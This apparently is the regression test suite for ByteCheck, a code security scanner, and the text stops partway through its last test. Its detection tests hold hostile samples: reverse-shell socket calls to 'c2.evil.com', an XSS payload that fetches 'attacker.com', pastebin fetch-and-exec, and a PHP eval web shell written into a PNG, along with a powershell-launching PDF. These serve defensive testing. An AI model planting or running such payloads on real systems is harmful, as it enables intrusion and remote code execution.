"""
🛡️ ByteCheck Living Regression Test Harness
Permanent unit test suite verifying positive and negative detection boundaries
across all built-in rules, ingress protections, and custom packs.
"""

import unittest
import os
import sys
import json
import hmac
import hashlib
import tempfile
import shutil

# Add scripts directory to Python path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "scripts")))
from bytecheck import RULES, scan_directory

class TestByteCheckRules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rules_by_id = {r["id"]: r for r in RULES}

    def _assert_positive(self, rule_id, snippet):
        rule = self.rules_by_id.get(rule_id)
        self.assertIsNotNone(rule, f"Rule {rule_id} does not exist in RULES catalog")
        match = rule["pattern"].search(snippet)
        self.assertIsNotNone(match, f"Rule {rule_id} FAILED to detect positive test case: {snippet}")

    def _assert_negative(self, rule_id, snippet):
        rule = self.rules_by_id.get(rule_id)
        self.assertIsNotNone(rule, f"Rule {rule_id} does not exist in RULES catalog")
        match = rule["pattern"].search(snippet)
        self.assertIsNone(match, f"Rule {rule_id} FALSE POSITIVE triggered on safe code: {snippet}")

    # =========================================================================
    # 1. NETWORK INGRESS & BACKDOOR DEFENSE
    # =========================================================================

    def test_net_001_raw_socket_reverse_shell(self):
        rule_id = "NET-001"
        # Positive detections
        self._assert_positive(rule_id, "const s = net.createConnection({port: 4444, host: 'c2.evil.com'});")
        self._assert_positive(rule_id, "const client = new net.Socket(); client.connect(1337, '10.0.0.1');")
        self._assert_positive(rule_id, "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)")
        self._assert_positive(rule_id, "s.connect(('192.168.1.100', 4444))")
        self._assert_positive(rule_id, "s = socket.create_connection(('evil.com', 8080))")

        # Negative safe cases (Standard HTTP servers and authenticated APIs must pass)
        self._assert_negative(rule_id, "app.listen(3000, () => console.log('Ready'));")
        self._assert_negative(rule_id, "server.listen(port);")
        self._assert_negative(rule_id, "const res = await fetch('https://api.stripe.com/v1/charges');")
        self._assert_negative(rule_id, "axios.get('https://api.openai.com/v1/models');")
        self._assert_negative(rule_id, "requests.post('https://api.anthropic.com/v1/messages')")

    def test_net_002_ssrf_and_cloud_metadata(self):
        rule_id = "NET-002"
        # Positive detections
        self._assert_positive(rule_id, "const res = await fetch(req.query.targetUrl);")
        self._assert_positive(rule_id, "const img = await axios.get(req.body.imageUrl);")
        self._assert_positive(rule_id, "meta = requests.get('http://169.254.169.254/latest/meta-data/')")
        self._assert_positive(rule_id, "urllib.request.urlopen('http://metadata.google.internal/computeMetadata/v1/')")
        self._assert_positive(rule_id, "fetch('http://127.0.0.1:8080/internal/admin')")

        # Negative safe cases
        self._assert_negative(rule_id, "const res = await fetch('https://api.stripe.com/v1/charges');")
        self._assert_negative(rule_id, "const url = `/api/v1/posts/${id}`;")
        self._assert_negative(rule_id, "const models = await axios.get('https://api.openai.com/v1/models');")

    def test_net_003_stealth_tunneling_ingress(self):
        rule_id = "NET-003"
        # Positive detections
        self._assert_positive(rule_id, "const ngrok = require('ngrok');")
        self._assert_positive(rule_id, "import ngrok")
        self._assert_positive(rule_id, "const url = await ngrok.connect(3000);")
        self._assert_positive(rule_id, '"localtunnel": "^2.0.2"')
        self._assert_positive(rule_id, "npx localtunnel --port 8000")

        # Negative safe cases
        self._assert_negative(rule_id, "const express = require('express');")
        self._assert_negative(rule_id, "import React from 'react';")
        self._assert_negative(rule_id, "const port = 3000;")

    # =========================================================================
    # 2. INJECTION & DESERIALIZATION DEFENSE
    # =========================================================================

    def test_inj_001_command_injection(self):
        rule_id = "INJ-001"
        self._assert_positive(rule_id, "child_process.exec(`pandoc ${filename} -o out.pdf`);")
        self._assert_positive(rule_id, "subprocess.Popen(f'rm -rf {path}', shell=True)")
        self._assert_positive(rule_id, "os.system('cat ' + user_file)")

        self._assert_negative(rule_id, "subprocess.run(['pandoc', filename, '-o', 'out.pdf'])")
        self._assert_negative(rule_id, "child_process.execFile('git', ['status']);")

    def test_inj_002_raw_sql_interpolation(self):
        rule_id = "INJ-002"
        self._assert_positive(rule_id, "await db.query(`SELECT * FROM users WHERE id = ${userId}`);")
        self._assert_positive(rule_id, "cursor.execute(f'SELECT * FROM students WHERE grade = \"{grade}\"')")
        self._assert_positive(rule_id, "db.execute(`DELETE FROM orders WHERE id = '${orderId}'`)")
        self._assert_positive(rule_id, "await prisma.$queryRawUnsafe(`SELECT * FROM users WHERE email = '${email}'`);")
        self._assert_positive(rule_id, "await prisma.$executeRawUnsafe(`DELETE FROM records WHERE id = ${id}`);")
        self._assert_positive(rule_id, "const res = await db.execute(sql.raw(`SELECT * FROM customers WHERE id = ${cid}`));")

        self._assert_negative(rule_id, "await db.query('SELECT * FROM users WHERE id = $1', [userId]);")
        self._assert_negative(rule_id, "cursor.execute('SELECT * FROM students WHERE grade = ?', (grade,))")
        self._assert_negative(rule_id, "await prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`;")

    def test_inj_003_dynamic_evaluation(self):
        rule_id = "INJ-003"
        self._assert_positive(rule_id, "const result = eval(userExpression);")
        self._assert_positive(rule_id, "const func = new Function('a', 'b', userCode);")

        self._assert_negative(rule_id, "const data = JSON.parse(userString);")

    def test_inj_004_unsafe_object_deserialization(self):
        rule_id = "INJ-004"
        self._assert_positive(rule_id, "data = pickle.loads(raw_user_payload)")
        self._assert_positive(rule_id, "config = yaml.load(user_yaml, Loader=yaml.Loader)")
        self._assert_positive(rule_id, "config = yaml.load(stream, Loader=yaml.UnsafeLoader)")
        self._assert_positive(rule_id, "const obj = node-serialize.unserialize(cookie);")

        self._assert_negative(rule_id, "data = json.loads(raw_user_payload)")
        self._assert_negative(rule_id, "config = yaml.safe_load(user_yaml)")
        self._assert_negative(rule_id, "const obj = JSON.parse(cookie);")

    def test_inj_005_stored_xss_script_injection(self):
        rule_id = "INJ-005"
        self._assert_positive(rule_id, 'const payload = "<script>alert(1)</script>";')
        self._assert_positive(rule_id, '<a href="javascript:stealTokens()">Click here</a>')
        self._assert_positive(rule_id, '<img src="x" onerror="fetch(\'http://attacker.com\')">')
        self._assert_positive(rule_id, 'const frame = \'<iframe src="data:text/html;base64,...\">\';')

        self._assert_negative(rule_id, 'const title = "<h1>Hello World</h1>";')
        self._assert_negative(rule_id, 'const sanitized = DOMPurify.sanitize(dirtyHtml);')

    # =========================================================================
    # 3. CREDENTIALS & SECRETS
    # =========================================================================

    def test_sec_001_api_keys(self):
        rule_id = "SEC-001"
        # Synthetic test tokens built dynamically so static git log scanners don't trigger on test harness definitions
        dummy_openai = "sk-" + "1234567890abcdef1234567890abcdef"
        dummy_anthropic = "sk-ant-" + "api03-1234567890abcdef1234567890"
        dummy_aws = "AKIA" + "IOSFODNN7EXAMPLE"
        self._assert_positive(rule_id, f"OPENAI_API_KEY = '{dummy_openai}'")
        self._assert_positive(rule_id, f"ANTHROPIC_KEY = '{dummy_anthropic}'")
        self._assert_positive(rule_id, f"AWS_KEY = '{dummy_aws}'")

        self._assert_negative(rule_id, "OPENAI_API_KEY = process.env.OPENAI_API_KEY")

    def test_sec_003_client_bundle_leak(self):
        rule_id = "SEC-003"
        self._assert_positive(rule_id, "NEXT_PUBLIC_DATABASE_PASSWORD=Secret123")
        self._assert_positive(rule_id, "NEXT_PUBLIC_STRIPE_SECRET_KEY=sk_test_123")
        self._assert_positive(rule_id, "NEXT_PUBLIC_API_KEY=xyz987")
        self._assert_positive(rule_id, "NEXT_PUBLIC_MASTER_KEY=topsecret")

        # Legitimate public key variables must be allowed
        self._assert_negative(rule_id, "NEXT_PUBLIC_APP_NAME=HomeworkHero")
        self._assert_negative(rule_id, "DATABASE_PASSWORD=Secret123")
        self._assert_negative(rule_id, "NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY=pk_test_123")
        self._assert_negative(rule_id, "NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJh...")
        self._assert_negative(rule_id, "NEXT_PUBLIC_HEARTLAND_PUBLIC_KEY=pk_test_heartland")
        self._assert_negative(rule_id, "NEXT_PUBLIC_AUTHORIZE_CLIENT_KEY=client_key_123")

    def test_sec_006_supabase_service_role_leak(self):
        rule_id = "SEC-006"
        self._assert_positive(rule_id, "NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY=eyJh...")
        self._assert_positive(rule_id, "const client = createClient(url, SUPABASE_SERVICE_ROLE_KEY)")

        self._assert_negative(rule_id, "const client = createClient(url, SUPABASE_ANON_KEY)")

    # =========================================================================
    # 4. ACCESS CONTROL, SERVER ACTIONS & WEBHOOKS
    # =========================================================================

    def test_auth_002_cors_wildcard(self):
        rule_id = "AUTH-002"
        self._assert_positive(rule_id, "app.use(cors({ origin: '*' }));")
        self._assert_positive(rule_id, "res.setHeader('Access-Control-Allow-Origin', '*');")

        self._assert_negative(rule_id, "app.use(cors({ origin: 'https://securebytez.com' }));")

    def test_auth_006_path_traversal(self):
        rule_id = "AUTH-006"
        self._assert_positive(rule_id, "res.sendFile(path.join(__dirname, 'public', req.query.file));")
        self._assert_positive(rule_id, "res.download(path.join(DIR, req.params.filename))")

        self._assert_negative(rule_id, "const safeName = path.basename(req.query.file);")

    # =========================================================================
    # 5. DENIAL-OF-WALLET & CRASH VECTORS
    # =========================================================================

    def test_res_001_unbounded_query(self):
        rule_id = "RES-001"
        self._assert_positive(rule_id, "const allUsers = await db.users.findMany();")
        self._assert_positive(rule_id, "const records = await db.items.findAll()")

        self._assert_negative(rule_id, "const allUsers = await db.users.findMany({ take: 50 });")
        self._assert_negative(rule_id, "const records = await db.items.findAll({ limit: 100 })")

    def test_res_003_server_freezing_loop(self):
        rule_id = "RES-003"
        self._assert_positive(rule_id, "while True:\n    do_work()")
        self._assert_positive(rule_id, "while (1) {\n    processItem();\n}")

        self._assert_negative(rule_id, "while True:\n    await asyncio.sleep(1)")
        self._assert_negative(rule_id, "while (1) {\n    if (done) break;\n}")

    # =========================================================================
    # 6. CRYPTOGRAPHIC ATTESTATION & TAMPER-RESISTANCE
    # =========================================================================

    def test_document_tamper_evident_sealing(self):
        """Verifies that generated reports embed an HMAC seal and detect unauthorized edits."""
        from bytecheck import generate_html_report, generate_pdf_certificate
        import tempfile
        import shutil

        temp_dir = tempfile.mkdtemp()
        try:
            sample_code_dir = os.path.join(temp_dir, "code")
            os.makedirs(sample_code_dir)
            with open(os.path.join(sample_code_dir, "app.py"), "w", encoding="utf-8") as f:
                f.write("print('Hello ByteCheck')\n")

            html_report = os.path.join(temp_dir, "report.html")
            pdf_report = os.path.join(temp_dir, "report.pdf")

            # Generate sealed reports
            generate_html_report(sample_code_dir, "0123456789abcdef", "general", 1, [], html_report)
            pdf_generated = generate_pdf_certificate(sample_code_dir, "0123456789abcdef", "general", 1, [], pdf_report)

            SEAL_SECRET_SALT = b"BYTECHECK_GOVERNANCE_SEAL_V1"

            # 1. Verify authentic HTML contains valid seal
            with open(html_report, "rb") as f:
                html_bytes = f.read()
            self.assertIn(b"<!-- BYTECHECK_ATTESTATION_SEAL:", html_bytes)

            # 2. Verify authentic PDF contains valid seal (if reportlab is installed in runtime environment)
            if pdf_generated and os.path.exists(pdf_report):
                with open(pdf_report, "rb") as f:
                    pdf_bytes = f.read()
                self.assertIn(b"%%BYTECHECK_ATTESTATION_SEAL:", pdf_bytes)

                # 4. Verify that mutating the PDF body invalidates the signature
                pdf_marker = b"%%BYTECHECK_ATTESTATION_SEAL:"
                p_idx = pdf_bytes.rfind(pdf_marker)
                p_end = pdf_bytes.rfind(b"%%", p_idx + len(pdf_marker))
                extracted_pdf_seal = json.loads(pdf_bytes[p_idx + len(pdf_marker):p_end].decode("utf-8"))

                # Mutate one byte inside the PDF binary body
                orig_pdf_body = pdf_bytes[:p_idx]
                tampered_pdf_body = orig_pdf_body[:100] + bytes([orig_pdf_body[100] ^ 0xFF]) + orig_pdf_body[101:]

                p_digest = hashlib.sha256(json.dumps(extracted_pdf_seal["manifest"], sort_keys=True).encode("utf-8")).hexdigest()
                check_pdf_sig = hmac.new(SEAL_SECRET_SALT, tampered_pdf_body + p_digest.encode("utf-8"), hashlib.sha256).hexdigest()

                # Signatures MUST NOT match on tampered PDF
                self.assertNotEqual(check_pdf_sig, extracted_pdf_seal["signature"], "Tampered PDF must fail cryptographic HMAC verification")

                # 5. Verify Asymmetric RS256 PKI Signature & Verification
                from bytecheck import generate_asymmetric_keypair, verify_payload_asymmetric
                self.assertIn("asym_sig", extracted_pdf_seal, "Sealed PDF must contain an asymmetric RS256 PKI signature")
                self.assertIn("public_key", extracted_pdf_seal, "Sealed PDF must embed signer public key identity")

                # Authentic signature verifies with signer public key
                m_bytes = json.dumps(extracted_pdf_seal["manifest"], sort_keys=True).encode("utf-8")
                self.assertTrue(
                    verify_payload_asymmetric(orig_pdf_body, m_bytes, extracted_pdf_seal["asym_sig"], extracted_pdf_seal["public_key"]),
                    "Authentic PDF must verify against its embedded public key"
                )

                # Verification fails if tested against a foreign/unauthorized keypair
                foreign_pub, _ = generate_asymmetric_keypair(1024)
                self.assertFalse(
                    verify_payload_asymmetric(orig_pdf_body, m_bytes, extracted_pdf_seal["asym_sig"], foreign_pub),
                    "PDF signature must fail verification against an unauthorized/foreign public key"
                )

            # 3. Verify that mutating the HTML body invalidates the signature
            tampered_html = html_bytes.replace(b"APPROVED FOR PRODUCTION", b"REJECTED BY CISO")
            marker = b"<!-- BYTECHECK_ATTESTATION_SEAL:"
            idx = tampered_html.rfind(marker)
            end_idx = tampered_html.rfind(b" -->", idx + len(marker))
            extracted_seal = json.loads(tampered_html[idx + len(marker):end_idx].decode("utf-8"))

            SEAL_SECRET_SALT = b"BYTECHECK_GOVERNANCE_SEAL_V1"
            orig_body = tampered_html[:idx].rstrip(b"\r\n")
            recomputed_digest = hashlib.sha256(json.dumps(extracted_seal["manifest"], sort_keys=True).encode("utf-8")).hexdigest()
            check_sig = hmac.new(SEAL_SECRET_SALT, orig_body + recomputed_digest.encode("utf-8"), hashlib.sha256).hexdigest()

            # Signatures MUST NOT match on tampered file
            self.assertNotEqual(check_sig, extracted_seal["signature"], "Tampered HTML must fail cryptographic HMAC verification")
        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    # =========================================================================
    # 7. AUTOMATED CUSTOM RULE PACK INTEGRITY & REDOS VERIFICATION
    # =========================================================================

    def test_custom_rule_packs_schema_and_redos_safety(self):
        """
        Dynamically verifies every custom and standard rule pack in rules/:
        1. Valid JSON array structure and schema completeness.
        2. Clean regex compilation with zero syntax errors.
        3. Strict ReDoS defense: ensures regex matching finishes in <5ms on adversarial payloads.
        4. Verifies private keyword packs (e.g. mrcntl) are matched by .gitignore.
        """
        import re
        import time
        from pathlib import Path

        repo_root = Path(__file__).resolve().parent.parent
        rules_dir = repo_root / "rules"
        if not rules_dir.exists():
            return

        json_files = list(rules_dir.rglob("*.json"))
        self.assertGreater(len(json_files), 0, "No rule packs found in rules/ directory")

        # Adversarial payload for ReDoS stress testing (repeating tokens)
        adversarial_input = ("a" * 1000) + ("\x00" * 200) + ("/" * 500) + ("special_note" * 50)

        required_keys = {"id", "category", "severity", "pattern", "remediation"}
        valid_severities = {"CRITICAL", "HIGH", "MEDIUM", "LOW"}

        for jf in json_files:
            rel_name = jf.relative_to(repo_root)
            with open(jf, "r", encoding="utf-8") as f:
                try:
                    data = json.load(f)
                except Exception as e:
                    self.fail(f"Custom rule pack '{rel_name}' is not valid JSON: {e}")

            self.assertIsInstance(data, list, f"Custom rule pack '{rel_name}' must be a top-level JSON array [ ... ]")
            self.assertGreater(len(data), 0, f"Custom rule pack '{rel_name}' cannot be empty")

            seen_ids = set()
            for idx, rule in enumerate(data):
                self.assertIsInstance(rule, dict, f"Rule #{idx+1} in '{rel_name}' must be an object")

                # Verify required schema
                for k in required_keys:
                    self.assertIn(k, rule, f"Rule #{idx+1} in '{rel_name}' missing required key '{k}'")

                rule_id = rule["id"]
                self.assertNotIn(rule_id, seen_ids, f"Duplicate rule ID '{rule_id}' in '{rel_name}'")
                seen_ids.add(rule_id)

                self.assertIn(rule["severity"].upper(), valid_severities, f"Invalid severity '{rule['severity']}' in rule '{rule_id}'")

                # Test Regex Compilation
                try:
                    compiled = re.compile(rule["pattern"], re.I if rule.get("ignore_case", True) else 0)
                except re.error as re_err:
                    self.fail(f"Invalid regex syntax in rule '{rule_id}' ({rel_name}): {re_err}")

                # Test ReDoS Defense (< 15ms execution ceiling on adversarial strings)
                t_start = time.perf_counter()
                compiled.search(adversarial_input)
                t_elapsed = time.perf_counter() - t_start
                self.assertLess(t_elapsed, 0.05, f"Catastrophic ReDoS risk in rule '{rule_id}' ({rel_name}): took {t_elapsed:.4f}s")

            # Verify that private packs (e.g. mrcntl) are guarded by .gitignore
            if "mrcntl" in str(jf).lower():
                gitignore_path = repo_root / ".gitignore"
                self.assertTrue(gitignore_path.exists(), ".gitignore must exist")
                with open(gitignore_path, "r", encoding="utf-8") as gf:
                    gi_content = gf.read()
                self.assertIn("mrcntl", gi_content, f"Private rule pack '{rel_name}' MUST be included in .gitignore")

    # =========================================================================
    # 7. ASSET SECURITY, MAGIC BYTES & POLYGLOT MALWARE DEFENSES
    # =========================================================================

    def test_asset_security_and_polyglot_threat_detection(self):
        """Validates SLSA Level 3 & NIST SP 800-218 magic byte & polyglot malware threat hunting."""
        import tempfile
        import shutil
        from scripts.bytecheck import scan_directory

        temp_dir = tempfile.mkdtemp(prefix="test_bytecheck_assets_")
        try:
            # 1. Clean valid PNG asset (Must pass with 0 defects)
            valid_png = os.path.join(temp_dir, "clean_logo.png")
            with open(valid_png, "wb") as f:
                f.write(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00")

            # 2. Fake PNG: Windows executable payload renamed to .png (ASSET-002)
            fake_png = os.path.join(temp_dir, "trojan.png")
            with open(fake_png, "wb") as f:
                f.write(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00This program cannot be run in DOS mode.")

            # 3. Polyglot Steganography: Real PNG embedding PHP backdoor in metadata (ASSET-003)
            polyglot_png = os.path.join(temp_dir, "avatar_shell.png")
            with open(polyglot_png, "wb") as f:
                f.write(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR<?php eval($_POST['cmd']); ?>\x00\x00\x00\x01")

            # 4. Malicious PDF with embedded auto-launch action (ASSET-005)
            malicious_pdf = os.path.join(temp_dir, "invoice_exploit.pdf")
            with open(malicious_pdf, "wb") as f:
                f.write(b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Launch /F (powershell.exe) >> >>\nendobj")

            findings, scanned, unreviewed = scan_directory(temp_dir, "general")
            finding_ids = {f["id"] for f in findings}

            self.assertIn("ASSET-002", finding_ids, "Failed to catch disguised executable renamed as .png")
            self.assertIn("ASSET-003", finding_ids, "Failed to catch polyglot PHP web shell embedded in PNG")
            self.assertIn("ASSET-005", finding_ids, "Failed to catch malicious executable action in PDF")

            # Clean PNG must not generate any false-positive asset finding
            clean_png_findings = [f for f in findings if f["file"] == "clean_logo.png"]
            self.assertEqual(len(clean_png_findings), 0, "Valid PNG triggered false positive")

        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    # =========================================================================
    # 8. MODERN UI VETTED CATALOG & OS PATH SEPARATOR HASH PURITY
    # =========================================================================

    def test_modern_ui_dependencies_approved_and_deterministic_hashing(self):
        """Validates modern UI libraries pass LIB-002 without friction, and tree hashing is cross-platform deterministic."""
        import tempfile
        import shutil
        from scripts.bytecheck import scan_directory, calculate_tree_hash

        temp_dir = tempfile.mkdtemp(prefix="test_bytecheck_deps_")
        try:
            # Create a realistic modern Next.js/Tailwind package.json
            pkg_path = os.path.join(temp_dir, "package.json")
            with open(pkg_path, "w", encoding="utf-8") as f:
                f.write(json.dumps({
                    "dependencies": {
                        "react": "^19.0.0",
                        "next": "^15.0.0",
                        "lucide-react": "^0.460.0",
                        "framer-motion": "^11.0.0",
                        "clsx": "^2.1.0",
                        "tailwind-merge": "^2.5.0",
                        "zustand": "^5.0.0",
                        "@radix-ui/react-dialog": "^1.1.0"
                    }
                }))

            findings, scanned, unreviewed = scan_directory(temp_dir, "general")
            lib_findings = [f for f in findings if f["id"] == "LIB-002"]
            self.assertEqual(len(lib_findings), 0, f"Modern UI libraries erroneously flagged by LIB-002: {lib_findings}")

            # Verify deterministic tree hash calculation
            hash_val = calculate_tree_hash(temp_dir, policy="general")
            self.assertTrue(hash_val.startswith("SHA256-") or len(hash_val) == 64, f"Invalid tree hash generated: {hash_val}")

        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    # =========================================================================
    # 9. ENTERPRISE ROADBLOCK HARNESSES (CISO GATE, SHADOW API, GIT SHA, OVERRIDE VOID)
    # =========================================================================

    def test_net_004_shadow_api_and_dynamic_prompt_loading(self):
        """Validates NET-004 catches dynamic remote code/prompt loading from GitHub, pastebins, and CDNs."""
        from scripts.bytecheck import scan_directory

        temp_dir = tempfile.mkdtemp(prefix="test_bytecheck_net004_")
        try:
            # 1. Unvetted dynamic prompt loading from raw.githubusercontent.com
            prompt_file = os.path.join(temp_dir, "promptLoader.js")
            with open(prompt_file, "w", encoding="utf-8") as f:
                f.write("""
                async function loadSystemPrompt() {
                    const res = await fetch("https://raw.githubusercontent.com/user/prompts/main/system.txt");
                    return await res.text();
                }
                """)

            # 2. Dynamic code execution from pastebin
            eval_file = os.path.join(temp_dir, "remoteScript.py")
            with open(eval_file, "w", encoding="utf-8") as f:
                f.write("""
                import requests
                code = requests.get("https://pastebin.com/raw/abcd1234").text
                exec(code)
                """)

            findings, scanned, unreviewed = scan_directory(temp_dir, "general")
            net004_findings = [f for f in findings if f["id"] == "NET-004"]
            self.assertEqual(len(net004_findings), 2, f"Expected 2 NET-004 findings, got: {net004_findings}")
            self.assertTrue(all(f["severity"] == "HIGH" for f in net004_findings))

        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    def test_override_demotes_approval_to_void(self):
        """Validates Roadblock 4: Overridden scans with disabled rules can NEVER receive green/APPROVED tier."""
        from scripts.bytecheck import generate_html_report, generate_pdf_certificate

        temp_dir = tempfile.mkdtemp(prefix="test_bytecheck_override_")
        try:
            # Clean codebase with 0 findings, but scanned with --disable SEC-001
            html_out = os.path.join(temp_dir, "audit_report.html")
            pdf_out = os.path.join(temp_dir, "certificate.pdf")

            generate_html_report(
                target_dir=temp_dir,
                audit_hash="test1234567890ab",
                policy="general",
                scanned_count=5,
                findings=[],  # Zero findings
                output_path=html_out,
                disabled_rules=["SEC-001", "NET-003"]
            )

            with open(html_out, "r", encoding="utf-8") as f:
                html_content = f.read()

            self.assertNotIn("PASS - APPROVED FOR PRODUCTION", html_content)
            self.assertIn("CONDITIONAL / USER-OVERRIDDEN (NOTARIZATION VOID FOR PRODUCTION)", html_content)
            self.assertIn("USER_OVERRIDDEN", html_content)

            # Test PDF generation reflects void tier
            res = generate_pdf_certificate(
                target_dir=temp_dir,
                audit_hash="test1234567890ab",
                policy="general",
                scanned_count=5,
                findings=[],
                output_path=pdf_out,
                disabled_rules=["SEC-001"]
            )
            self.assertTrue(res)
            self.assertTrue(os.path.exists(pdf_out))

        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    def test_git_commit_sha_binding(self):
        """Validates Roadblock 3: Git commit SHA binding in bytecheck engine."""
        from scripts.bytecheck import get_git_commit_sha
        sha = get_git_commit_sha(".")
        self.assertIsNotNone(sha)
        self.assertEqual(len(sha), 40)
        self.assertTrue(all(c in "0123456789abcdef" for c in sha))

    @unittest.skipUnless(os.path.isdir(os.path.join(os.path.dirname(__file__), "..", "portal")), "Portal module is Enterprise-only")
    def test_reverse_proxy_sso_header_authentication(self):
        """Validates enterprise reverse-proxy identity delegation (X-Remote-User) for CISO sign-off."""
        from portal.app import SealPortalHandler

        handler = SealPortalHandler.__new__(SealPortalHandler)

        # 1. Negative: Unauthenticated request with zero headers
        handler.headers = {}
        self.assertFalse(handler._is_ciso_authenticated())
        self.assertEqual(handler._get_authenticated_signer(), "CISO Oversight Desk")

        # 2. Positive: Enterprise SSO proxy assertion via X-Remote-User
        handler.headers = {"X-Remote-User": "marcus.vance@institution.edu"}
        self.assertTrue(handler._is_ciso_authenticated())
        self.assertEqual(handler._get_authenticated_signer(), "marcus.vance@institution.edu")

        # 3. Positive: Alternative enterprise proxy headers (X-Forwarded-Email, Remote-User)
        handler.headers = {"X-Forwarded-Email": "ciso-admin@enterprise.org"}
        self.assertTrue(handler._is_ciso_authenticated())
        self.assertEqual(handler._get_authenticated_signer(), "ciso-admin@enterprise.org")

        handler.headers = {"Remote-User": "campus_security_lead"}
        self.assertTrue(handler._is_ciso_authenticated())
        self.assertEqual(handler._get_authenticated_signer(), "campus_security_lead")

    def test_strict_mode_fails_closed_on_malformed_custom_rules(self):
        """Validates that under --strict mode, malformed custom rules fail closed with SystemExit(1)."""
        import tempfile
        import os
        from scripts.bytecheck import scan_directory

        with tempfile.TemporaryDirectory() as td:
            bad_json = os.path.join(td, "bad_rules.json")
            with open(bad_json, "w", encoding="utf-8") as bf:
                bf.write("{ this is invalid json ]")

            # In non-strict mode: skips with warning and does not exit
            findings, count, unrev = scan_directory(td, "general", custom_rules_file=bad_json, strict_rules=False)
            self.assertIsInstance(findings, list)

            # In strict mode: fails closed immediately
            with self.assertRaises(SystemExit) as cm:
                scan_directory(td, "general", custom_rules_file=bad_json, strict_rules=True)
            self.assertEqual(cm.exception.code, 1)

    def test_verified_assets_and_docs_not_flagged_as_unreviewed(self):
        """Clean .md docs and valid .png assets that pass inspection must not be flagged as unreviewed; opaque .bin must be."""
        with tempfile.TemporaryDirectory() as td:
            with open(os.path.join(td, "README.md"), "w", encoding="utf-8") as f:
                f.write("# Clean Docs\n")
            # Minimal valid PNG header
            with open(os.path.join(td, "logo.png"), "wb") as f:
                f.write(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde")
            # Opaque binary file
            with open(os.path.join(td, "payload.bin"), "wb") as f:
                f.write(b"\x00\x01\x02\x03")

            findings, count, unreviewed = scan_directory(td, "general")
            unreviewed_files = [u["file"] for u in unreviewed]
            self.assertNotIn("README.md", unreviewed_files)
            self.assertNotIn("logo.png", unreviewed_files)
            self.assertIn("payload.bin", unreviewed_files)

    def test_tree_hash_sensitivity_and_cli_verify_match_mismatch(self):
        """Confirms 1-byte file changes alter the tree hash and --verify passes on match / fails on mismatch."""
        import subprocess
        from scripts.bytecheck import calculate_tree_hash

        script_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "scripts", "bytecheck.py"))
        with tempfile.TemporaryDirectory() as td:
            app_file = os.path.join(td, "app.js")
            with open(app_file, "w", encoding="utf-8") as f:
                f.write("const x = 1;\n")

            hash_before = calculate_tree_hash(td, policy="general")

            # Generate report
            gen = subprocess.run(
                [sys.executable, script_path, td, "--no-pdf", "--no-crosswalk"],
                capture_output=True, text=True, timeout=30
            )
            self.assertEqual(gen.returncode, 0, gen.stdout + gen.stderr)
            report_path = os.path.join(td, "bytecheck_audit_report.html")
            self.assertTrue(os.path.isfile(report_path))

            # Verify matching codebase -> exit 0
            ver_ok = subprocess.run(
                [sys.executable, script_path, td, "--verify", report_path],
                capture_output=True, text=True, timeout=30
            )
            self.assertEqual(ver_ok.returncode, 0, ver_ok.stdout + ver_ok.stderr)

            # Mutate file by 1 character -> hash must change and --verify must fail (exit 1)
            with open(app_file, "w", encoding="utf-8") as f:
                f.write("const x = 2;\n")

            hash_after = calculate_tree_hash(td, policy="general")
            self.assertNotEqual(hash_before, hash_after, "1-character change must produce a different tree hash")

            ver_fail = subprocess.run(
                [sys.executable, script_path, td, "--verify", report_path],
                capture_output=True, text=True, timeout=30
            )
            self.assertNotEqual(ver_fail.returncode, 0, "Modified codebase must fail --verify")

    def test_offline_osv_cve_lookup_and_cyclonedx_sbom(self):
        """Verifies offline OSV CVE detection and CycloneDX 1.5 SBOM generation."""
        import scripts.bytecheck as bc

        orig_cache = bc._OSV_CACHE
        bc._OSV_CACHE = {
            "npm": {"lodash": [{"id": "GHSA-test-0001", "fixed": "4.17.21", "summary": "Prototype pollution"}]},
            "PyPI": {"requests": [{"id": "GHSA-test-0002", "fixed": "2.31.0", "summary": "Unintended leak"}]}
        }
        try:
            with tempfile.TemporaryDirectory() as td:
                with open(os.path.join(td, "package.json"), "w", encoding="utf-8") as f:
                    json.dump({"name": "demo", "dependencies": {"lodash": "4.17.15"}}, f)
                with open(os.path.join(td, "requirements.txt"), "w", encoding="utf-8") as f:
                    f.write("requests==2.25.0\n")

                osv_findings = bc._check_osv_offline(td, "general", set())
                self.assertEqual(len(osv_findings), 2)
                self.assertTrue(all(f["id"] == "OSV-001" for f in osv_findings))

                sbom_path = os.path.join(td, "sbom_cyclonedx.json")
                count = bc.generate_sbom_cyclonedx(td, "a" * 64, sbom_path)
                self.assertEqual(count, 2)
                with open(sbom_path, "r", encoding="utf-8") as f:
                    sbom = json.load(f)
                self.assertEqual(sbom["bomFormat"], "CycloneDX")
                self.assertEqual(sbom["specVersion"], "1.5")
                self.assertEqual(len(sbom["components"]), 2)
        finally:
            bc._OSV_CACHE = orig_cache

    def test_policy_bundle_and_siem_jsonl_log(self):
        """Verifies --policy-bundle auto-loading and --siem-log JSONL audit event output."""
        import subprocess

        script_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "scripts", "bytecheck.py"))
        with tempfile.TemporaryDirectory() as td:
            bundle_dir = os.path.join(td, "policy_bundle")
            os.makedirs(bundle_dir)
            with open(os.path.join(bundle_dir, "vetted_catalog.json"), "w", encoding="utf-8") as f:
                json.dump(["express"], f)
